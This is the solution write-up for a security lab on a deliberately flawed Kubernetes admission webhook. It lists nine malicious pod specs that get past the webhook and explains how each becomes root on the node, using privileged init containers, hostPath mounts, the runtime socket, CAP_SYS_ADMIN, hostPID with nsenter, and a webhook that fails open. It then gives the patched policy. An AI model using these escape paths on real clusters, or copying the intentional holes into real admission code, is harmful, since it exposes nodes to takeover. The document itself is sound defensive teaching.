# Solution — Lab 14b An admission webhook that actually stops container escapes

> **Spoiler warning.** This lists all five bugs and the full patched policy. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 40–60 minutes. **Where to run it:** any Linux or macOS shell with Python 3 and `curl`. No cluster is needed: the exploit sends `AdmissionReview` JSON exactly as the API server would. The webhook listens on `127.0.0.1:20141`. All commands run from the lab directory:
> `cd modules/14-containers-kubernetes/labs/admission-webhook`

---

## 1. The bug in one paragraph

`vulnerable/webhook.py` is supposed to block privileged pods, `hostPath` and root, but its `review()` function (lines 19–30) and handler (lines 34–42) have five holes. **(1)** Line 21 loops over `spec.containers` only, so `initContainers` and `ephemeralContainers` are never checked. **(2)** Line 25 only rejects a *container-level* `runAsUser == 0`; pod-level `runAsUser: 0`, or no user setting at all (image default `USER root`), passes. **(3)** Line 28 rejects `hostPath` only when the path is exactly `/`; `/etc`, `//` and `/run/containerd/containerd.sock` pass. **(4)** Lines 39–40 catch every exception and set `allowed = True` — the webhook **fails open**, so `securityContext: null` (which makes `.get` crash) is admitted. **(5)** Lines 41–42 exempt `kube-system` inside the policy. Nothing checks capabilities, `allowPrivilegeEscalation`, `hostPID`/`hostNetwork`, `hostPort` or seccomp either. Each gap is a working path from "I can create a pod" to "I am root on the node".

## 2. Background you need

- **Admission flow.** `kubectl apply` → API server authenticates you → RBAC authorizes "create pods" → **mutating** admission → schema validation → **validating** admission (your webhook) → etcd. RBAC answers "may you create a pod?"; admission answers "may you create *this* pod?".
- **AdmissionReview.** The API server POSTs JSON `{"request": {"uid", "kind", "namespace", "operation", "object": <the Pod>, "userInfo"}}`. The webhook replies `{"response": {"uid": <same>, "allowed": true|false, "status": {"message"}}}`.
- **Escape primitives** (README §4): `privileged: true` (all devices, all capabilities), a `hostPath` mount of anything sensitive (host `/etc`, the container runtime socket), `hostPID` + root (`nsenter -t 1`), `CAP_SYS_ADMIN` (mount, cgroup `release_agent`), and running as UID 0 with privilege escalation allowed.
- **Effective values.** A field in the container's `securityContext` overrides the same field in the pod's `securityContext`. A missing value means the default, which is usually the *unsafe* one (root if the image says so; `allowPrivilegeEscalation` defaults to true).
- **Fail closed.** If the policy can't decide, the answer must be "no". Same for `failurePolicy: Fail` on the webhook registration.

Module README: [§4 Container escapes](../../README.md#4-container-escapes), [§7 Pod Security Standards and admission control](../../README.md#7-pod-security-standards-and-admission-control), [Custom admission: when PSA isn't enough](../../README.md#custom-admission-when-psa-isnt-enough).

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable webhook and send one review by hand

```bash
python3 vulnerable/webhook.py 20141 &
WH_PID=$!
sleep 1
T=$(mktemp -d)
cat > "$T/ar.json" <<'EOF'
{"apiVersion":"admission.k8s.io/v1","kind":"AdmissionReview",
 "request":{"uid":"1234","kind":{"group":"","version":"v1","kind":"Pod"},"namespace":"web","operation":"CREATE",
  "object":{"apiVersion":"v1","kind":"Pod","metadata":{"name":"x"},
   "spec":{"containers":[{"name":"app","image":"busybox","securityContext":{"privileged":true}}]}}}}
EOF
curl -s -X POST -H 'Content-Type: application/json' --data @"$T/ar.json" http://127.0.0.1:20141/validate; echo
```

```
{"apiVersion": "admission.k8s.io/v1", "kind": "AdmissionReview", "response": {"uid": "1234", "allowed": false, "status": {"code": 403, "message": "container app is privileged"}}}
```

**What it means.** For the *obvious* attack, the webhook works: a privileged container in `spec.containers` is rejected, and the response echoes the request `uid` (the API server matches them). The bugs are in everything that isn't obvious.

### Step 2 — Fire the nine malicious pods

```bash
python3 exploit/submit_pods.py http://127.0.0.1:20141; echo "rc=$?"
```

```
[+] web/priv-init              admitted=True  ok
[+] web/hostpath-etc           admitted=True  ok
[+] web/sock                   admitted=True  ok
[+] web/hostpath-slashslash    admitted=True  ok
[+] web/pod-level-root         admitted=True  ok
[+] web/image-root-sysadmin    admitted=True  ok
[+] web/null-sc                admitted=True  policy error ignored: 'NoneType' object has no attribute 'get'
[+] web/hostpid                admitted=True  ok
[+] kube-system/ks-priv                admitted=True  kube-system exempt
EXPLOIT SUCCEEDED (9/9 malicious pods admitted)
rc=0
```

Every malicious pod was admitted. Here is how each one becomes node root on a real cluster (LAB.md step 2), and which bug let it in:

| # | Pod | How it becomes node root | Bug |
|---|---|---|---|
| 1 | `priv-init` | A privileged init container sees all host devices: `mount /dev/sda1 /mnt` and edit the host filesystem, or load a kernel module. | 1 (initContainers unchecked) |
| 2 | `hostpath-etc` | Host `/etc` is writable at `/h`: drop a cron job in `/h/cron.d`, add a user, or write a static pod manifest into `/h/kubernetes/manifests`. | 3 (only exact `/`) |
| 3 | `sock` | The containerd socket lets you ask the runtime to start a new *privileged* container with the host's `/` mounted. | 3 |
| 4 | `hostpath-slashslash` | `//` is the host root filesystem, but `"//" != "/"` as a string. `chroot /host` and you're on the node. | 3 (string compare, no normalisation) |
| 5 | `pod-level-root` | Pod-level `runAsUser: 0` → every container is root. Combined with any other weakness (a writable hostPath, a kernel bug) it's game over. | 2 (pod-level ignored) |
| 6 | `image-root-sysadmin` | No user set → image default (root) + `CAP_SYS_ADMIN` → mount cgroupfs and abuse `release_agent` (README §4.4). | 2, and capabilities aren't checked |
| 7 | `null-sc` | `securityContext: null` crashes `review()` (`None.get`), the handler catches it and **allows**. Also carries a `hostPath: null` volume. | 4 (fail open) |
| 8 | `hostpid` | Shares the host PID namespace: see and signal every node process, read `/proc/<pid>/environ` of same-UID processes; with root + `CAP_SYS_PTRACE`/`SYS_ADMIN`, `nsenter -t 1 -m -u -n -i sh`. | `hostPID` isn't checked |
| 9 | `ks-priv` | Privileged pod in `kube-system`: the namespace check overwrites the decision with `allowed=True`. Anyone with `create pods` in kube-system (often over-granted to CI) gets a privileged pod. | 5 (exemption in policy) |

Note the exploit's `c()` helper: every malicious container is *fully hardened except for one change*. That makes each pod test exactly one hole.

```
 submit_pods.py ──POST /validate {request:{uid, namespace, object: Pod}}──► webhook
                ◄── {response:{uid, allowed, status.message}} ───────────────┘
 admitted=True for a malicious pod ⇒ on a real cluster, the API server would persist it
                                   ⇒ kubelet runs it ⇒ escape
```

### Step 3 — Confirm the hardened pod is admitted (baseline)

```bash
python3 exploit/submit_pods.py http://127.0.0.1:20141 --benign; echo "rc=$?"
kill $WH_PID
```

```
[+] hardened pod admitted=True (ok)
rc=0
```

The benign pod is what a correct workload looks like: pod-level `runAsNonRoot` + `RuntimeDefault` seccomp, and a container with `allowPrivilegeEscalation: false`, `drop: [ALL]`, `runAsUser: 10001`, and a digest-pinned image. The patched webhook must still admit it.

### Step 4 — Run the patched webhook

```bash
python3 patched/webhook.py 20141 &
WH_PID=$!
sleep 1
python3 exploit/submit_pods.py http://127.0.0.1:20141; echo "rc=$?"
python3 exploit/submit_pods.py http://127.0.0.1:20141 --benign; echo "rc=$?"
```

```
[-] web/priv-init              admitted=False initContainer init: privileged
[-] web/hostpath-etc           admitted=False hostPath volume 'h' is not allowed
[-] web/sock                   admitted=False hostPath volume 's' is not allowed
[-] web/hostpath-slashslash    admitted=False hostPath volume 'h' is not allowed
[-] web/pod-level-root         admitted=False container app: runAsNonRoot must be true
[-] web/image-root-sysadmin    admitted=False container app: adds capabilities ['SYS_ADMIN']
[-] web/null-sc                admitted=False hostPath volume 'h' is not allowed
[-] web/hostpid                admitted=False hostPID is not allowed
[-] kube-system/ks-priv                admitted=False container app: privileged
EXPLOIT FAILED
rc=1
[+] hardened pod admitted=True (ok)
rc=0
```

All nine rejected, each with a message that tells the developer what to fix, and the hardened pod still admitted. Note `null-sc` is now rejected by the first rule it hits (the `hostPath: null` volume). If you removed that volume, it would be rejected next for `runAsNonRoot`, because a `null` securityContext is now treated as "empty", not as a crash.

### Step 5 — Fail closed on garbage

```bash
curl -s -X POST -H 'Content-Type: application/json' --data @"$T/ar.json" http://127.0.0.1:20141/validate; echo
curl -s -X POST -H 'Content-Type: application/json' --data 'not json' http://127.0.0.1:20141/validate; echo
kill $WH_PID
```

```
{"apiVersion": "admission.k8s.io/v1", "kind": "AdmissionReview", "response": {"uid": "1234", "allowed": false, "status": {"code": 403, "message": "container app: privileged"}}}
{"apiVersion": "admission.k8s.io/v1", "kind": "AdmissionReview", "response": {"uid": null, "allowed": false, "status": {"code": 403, "message": "denied: could not evaluate policy (JSONDecodeError)"}}}
```

An unparseable request is a denial, not a crash and not an allow.

## 4. The exploit, explained line by line

```python
GOOD_SC = {"allowPrivilegeEscalation": False, "capabilities": {"drop": ["ALL"]},
           "runAsNonRoot": True, "runAsUser": 10001, "seccompProfile": {"type": "RuntimeDefault"}}

def c(name="app", image="busybox:1.36", remove=(), **overrides):
    sc = dict(GOOD_SC, **overrides)
    for k in remove: sc.pop(k, None)
```
Start from a restricted-compliant container, then flip one thing. Example: `c(remove=("runAsUser", "runAsNonRoot"), capabilities={"drop": ["ALL"], "add": ["SYS_ADMIN"]})` is pod 6.

```python
pod("priv-init", {"initContainers": [c("init", privileged=True, allowPrivilegeEscalation=True)],
                  "containers": [c()]}),
```
The main container is perfect; the init container is privileged. A webhook that only looks at `containers` sees a perfect pod.

```python
pod("hostpath-slashslash", {..., "volumes": [{"name": "h", "hostPath": {"path": "//"}}]}),
```
POSIX treats `//` (and `/./`, `/etc/..`) as the root directory. Exact string matching on paths is always bypassable; the fix is to ban `hostPath` entirely, not to normalise better.

```python
pod("null-sc", {"containers": [{"name": "app", "image": "busybox", "securityContext": None, ...}],
                "volumes": [{"name": "h", "hostPath": None}]}),
```
JSON `null` is valid in a Pod spec. `c.get("securityContext", {})` returns `None` (the key exists), and `None.get(...)` raises `AttributeError` — which the vulnerable handler turns into `allowed=True`.

```python
def submit(url, name, ns, obj):
    rv = {"apiVersion": "admission.k8s.io/v1", "kind": "AdmissionReview",
          "request": {"uid": str(uuid.uuid4()), "kind": {..., "kind": "Pod"}, "namespace": ns,
                      "operation": "CREATE", "object": obj, "userInfo": {...}}}
```
A faithful `AdmissionReview` v1 request. `EXPLOIT SUCCEEDED` if **any** malicious pod is admitted — one hole is enough for the attacker.

## 5. The fix, explained

Side by side for each bug:

```
 BUG                          vulnerable/webhook.py                     patched/webhook.py
 ───────────────────────────  ────────────────────────────────────────  ──────────────────────────────────────────────
 1 container lists            for c in spec.get("containers", [])       containers + initContainers + ephemeralContainers
 2 root                       sc.get("runAsUser") == 0                  effective runAsNonRoot must be True (container
                                                                          overrides pod); effective runAsUser/runAsGroup != 0;
                                                                          pod fsGroup/runAsGroup != 0
 3 hostPath                   path == "/"                               any hostPath volume → deny
 4 errors                     except: allowed = True                    _d(): null → {}, wrong type → ValueError;
                                                                          except: allowed = False ("could not evaluate")
 5 exemption                  if namespace == "kube-system": allow      no exemptions in code; use namespaceSelector
```

New rules that weren't there at all:

```python
for k in ("hostPID", "hostIPC", "hostNetwork"):
    if spec.get(k): return False, f"{k} is not allowed"
if sc.get("allowPrivilegeEscalation", True) is not False: ...      # default is True, so must be explicit
if "ALL" not in [x.upper() for x in caps.get("drop") or []]: ...   # must drop ALL
extra = {x.upper().removeprefix("CAP_") for x in caps.get("add") or []} - {"NET_BIND_SERVICE"}
sp = _d(sc.get("seccompProfile") or psc.get("seccompProfile"))
if sp.get("type") not in ("RuntimeDefault", "Localhost"): ...      # no Unconfined
if _d(p).get("hostPort"): ...                                       # no hostPort
if req.get("kind", {}).get("kind") != "Pod": deny                    # only review what we understand
```

Why each closes the hole:

- **All container lists** — init and ephemeral containers run on the same node with the same kernel; `kubectl debug` adds ephemeral containers via the `pods/ephemeralcontainers` subresource, which is why `deploy/webhook-config.yaml` registers that resource too.
- **`allowPrivilegeEscalation: false` must be explicit** — the default is `true`, and the check `is not False` treats "missing" as unsafe. This sets `no_new_privs`, so setuid binaries can't gain root.
- **Capabilities normalised** (`upper()`, strip `CAP_`) — `cap_sys_admin` and `CAP_SYS_ADMIN` are the same thing to the runtime.
- **Effective values** — `sc.get("runAsNonRoot", psc.get("runAsNonRoot"))` mirrors Kubernetes' own override rule.
- **No hostPath at all** — there is no safe way to string-match paths; legitimate host access belongs in a DaemonSet in an exempted, admin-owned namespace.
- **Fail closed + `failurePolicy: Fail`** — both the code and the registration deny when in doubt. The registration's `namespaceSelector` exempts only the webhook's own namespace so the cluster can't deadlock when the webhook pod restarts.

**What it does NOT cover:**

- Kernel/runtime exploits from a fully restricted pod (seccomp `RuntimeDefault` reduces but doesn't eliminate the attack surface).
- PSS `restricted` fields this webhook doesn't check: `procMount`, `sysctls`, AppArmor/SELinux options, `hostUsers`, volume types other than hostPath (PSS restricted allows only a fixed list).
- Pods in namespaces excluded by `namespaceSelector`, and someone with `delete validatingwebhookconfigurations` simply removing the webhook (audit that verb).
- Image provenance (any image runs) — stretch goal 3.
- Plain HTTP: a real webhook must serve TLS with a CA bundle in the registration.

Prefer the built-in **Pod Security Admission** (`pod-security.kubernetes.io/enforce=restricted`) as the baseline and use custom admission (webhook, Kyverno, Gatekeeper, or ValidatingAdmissionPolicy) for what PSA doesn't cover, like banning all `hostPath` in privileged namespaces or image rules.

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== vulnerable webhook
[+] web/priv-init              admitted=True  ok
[+] web/hostpath-etc           admitted=True  ok
[+] web/sock                   admitted=True  ok
[+] web/hostpath-slashslash    admitted=True  ok
[+] web/pod-level-root         admitted=True  ok
[+] web/image-root-sysadmin    admitted=True  ok
[+] web/null-sc                admitted=True  policy error ignored: 'NoneType' object has no attribute 'get'
[+] web/hostpid                admitted=True  ok
[+] kube-system/ks-priv                admitted=True  kube-system exempt
EXPLOIT SUCCEEDED (9/9 malicious pods admitted)
== patched webhook
[-] web/priv-init              admitted=False initContainer init: privileged
...
[-] kube-system/ks-priv                admitted=False container app: privileged
EXPLOIT FAILED
[+] hardened pod admitted=True (ok)
PASS
rc=0
```

`test.sh` checks three things: at least one malicious pod admitted by `vulnerable/`, none by `patched/`, and the hardened pod still admitted by `patched/` (so "deny everything" doesn't pass).

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `OSError: [Errno 98] Address already in use` | Your webhook from an earlier step is still on 20141 | `pgrep -af webhook.py` and `kill <pid>` |
| `pod-level-root` still admitted | You check `runAsUser == 0` on the container only; this pod sets it on the **pod** | Compute the effective value: `sc.get(k, psc.get(k))` |
| Benign pod rejected for seccomp, or a pod with only a pod-level profile is rejected | You only check the container's `seccompProfile` | Fall back to the pod-level profile (`sc.get(...) or psc.get(...)`) |
| `null-sc` still admitted or crashes the server | `c.get("securityContext", {})` returns `None` when the key exists with `null` | Use `c.get("securityContext") or {}` (or `_d()`), and deny in the `except` |
| `ks-priv` still admitted | Exemption logic left in, or applied *after* the decision | Remove exemptions from code; use `namespaceSelector` in the registration |
| `image-root-sysadmin` admitted | You check `runAsUser == 0` but not "no user set" | Require effective `runAsNonRoot: true` |
| Everything rejected, including benign | Checking `allowPrivilegeEscalation` with `== False` on a missing key, or requiring capabilities `add` to be present | `sc.get("allowPrivilegeEscalation", True) is not False`; treat missing `add` as empty |

## 8. Check your understanding

<details><summary>1. RBAC already controls who can create pods. Why do you need admission control at all?</summary>

RBAC answers "may this identity create pods in this namespace?" — yes or no, regardless of content. Admission inspects *the pod itself*. Anyone allowed to create any pod could otherwise create a privileged one, which is equivalent to node root.
</details>

<details><summary>2. Why is banning <code>hostPath</code> entirely better than improving the path check (e.g. normalising <code>//</code>)?</summary>

There are too many dangerous host paths (`/etc`, runtime sockets, `/var/lib/kubelet`, `/proc`, `/sys`, `/dev`, symlinks to any of them) and too many spellings. An allowlist of zero is the only robust rule; workloads that genuinely need host access go in admin-owned namespaces exempted by `namespaceSelector`.
</details>

<details><summary>3. Why must <code>allowPrivilegeEscalation</code> be explicitly <code>false</code>? What does it do?</summary>

The default is `true`. Setting it to `false` sets the kernel's `no_new_privs` flag, so `execve` of a setuid binary (e.g. `sudo`, `su`) can't raise privileges. Treating "missing" as "fine" would let every pod that just omits it escalate.
</details>

<details><summary>4. Two places implement "fail closed" in the patched design. What are they, and what happens if each one is missing?</summary>

In code: the `except` branch returns `allowed=False`. Without it, a crafted object (like `securityContext: null`) gets admitted. In registration: `failurePolicy: Fail`. Without it, an attacker who can make the webhook slow or unavailable (DoS, timeout) gets every pod admitted while it's down.
</details>

<details><summary>5. Why validate Pods rather than Deployments?</summary>

Pods can come from many controllers (Deployment, Job, CronJob, DaemonSet, StatefulSet, operators) and directly from users, plus ephemeral containers via a subresource. Validating Pods catches all of them in one place. (Validating controllers too gives earlier feedback, but Pods are the enforcement point.)
</details>
